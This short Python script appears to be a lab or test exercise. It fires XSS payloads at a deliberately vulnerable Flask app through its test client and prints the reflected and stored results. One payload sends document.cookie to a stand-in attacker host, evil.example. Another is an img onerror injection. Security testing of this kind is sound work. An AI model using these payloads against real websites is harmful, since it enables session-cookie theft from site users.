"""Fire XSS payloads at the vulnerable app with Flask's test client."""

from vulnerable_xss import app

client = app.test_client()

payload = "<script>fetch('//evil.example/?c='+document.cookie)</script>"
response = client.get("/search", query_string={"q": payload})
print("reflected:", response.get_data(as_text=True)[:76])

client.post("/comments", data={"body": '<img src=x onerror="alert(1)">'})
client.post("/comments", data={"body": "Great runbook, thanks!"})
html = client.get("/comments").get_data(as_text=True)
print("stored:\n" + html.replace("</li>", "</li>\n"))
